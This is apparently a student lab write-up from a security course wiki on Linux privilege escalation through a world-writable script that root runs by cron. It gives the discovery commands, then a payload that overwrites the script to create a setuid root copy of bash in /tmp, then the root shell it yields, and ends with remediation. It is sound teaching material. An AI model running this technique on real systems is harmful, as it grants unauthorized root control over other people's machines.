## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-7-%E2%80%90-Linux-Privilege-Escalation)

# Discovery
<img width="648" height="205" alt="image" src="https://github.com/user-attachments/assets/24e6c00f-deb3-4e0b-8dd0-99102d8f6fe3" />

```
ls -la /opt/lab/scripts/rotate.sh    # -rwxrwxrwx root root
-rwxrwxrwx 1 root root 128 Mar  5 09:12 /opt/lab/scripts/rotate.sh

cat /etc/cron.d/lab-rotate           # root runs it
*/5 * * * * root /opt/lab/scripts/rotate.sh

find / -perm -0002 -type f 2>/dev/null | grep -v -E '^/(proc|sys|dev|run|tmp|var/tmp)'
```

<img width="847" height="209" alt="image" src="https://github.com/user-attachments/assets/466851cf-52d2-42c9-9faa-719a43c9ce50" />


| Command | Output |
| - | - | 
| `ls -la /opt/lab/scripts/rotate.sh` | shows the file's mode string -rwxrwxrwx: every write bit set = world-writable. | 
| `cat /etc/cron.d/lab-rotate` | shows root's schedule: every 5 minutes, as root, this script. | 
| `find / -perm -0002 -type f` | search from the top for regular files (-type f) whose mode includes 0002 (-perm -0002 = the "other write" bit is set = world-writable). | 
| pipe symbol | sends the list of paths into grep for filtering | 
| `grep -v -E '^/(proc sys dev run tmp var/tmp)'` | grep filters text; -v inverts the match (show the lines that do not match); -E enables the extended regex syntax; the pattern ^/(proc sys dev run tmp var/tmp) matches paths starting with any of those noisy system and temp folders (^ = start of the line, (a b c) = "a or b or c"). Net effect: hide the expected world-writable noise so real files stand out. | 

# Exploitation
<img width="661" height="207" alt="image" src="https://github.com/user-attachments/assets/2e2d3e3a-9c56-4fc6-b821-a1991e4f199b" />

## Step 1: Overwrite the contents with the payload. 
* Same heredoc pattern as V1: cat > file <<'EOF' replaces everything in the file with the lines you type until EOF. Because you only change contents, the file stays executable - no chmod needed here.

```
cat > /opt/lab/scripts/rotate.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
```

<img width="494" height="129" alt="image" src="https://github.com/user-attachments/assets/8646de78-cc70-423f-abf6-2ed75ba51889" />

## Step 2: Wait ≤5 minutes (the cron line is */5 * * * *, so root runs your code at the next 5-minute boundary), then:
```
/tmp/rootshell -p    # bash keeps euid 0 with -p
id                   # uid=0(root)
uid=0(root) gid=0(root) groups=0(root)
```

<img width="664" height="116" alt="image" src="https://github.com/user-attachments/assets/cddfb9c6-4c7d-499c-ac8a-950335641659" />

***

<img width="653" height="154" alt="image" src="https://github.com/user-attachments/assets/d7c01a24-3032-4729-b1fa-382dd5d0a76d" />

## Proof
* id prints uid=0(root) in the new shell. For file evidence, use the payload id > /tmp/pwned_3 and check ls -la /tmp/pwned_3 - it appears owned by root. Clean up when finished.
<img width="648" height="224" alt="image" src="https://github.com/user-attachments/assets/c44f1823-1514-4f7a-8593-a43fb1519aa6" />

## Remediation
* Root-run scripts must be owned by root and not writable by anyone else (0755). Audit cron-referenced files for their modes regularly; a world-writable file anywhere under an /etc/cron.d/ reference is an incident, not a finding.









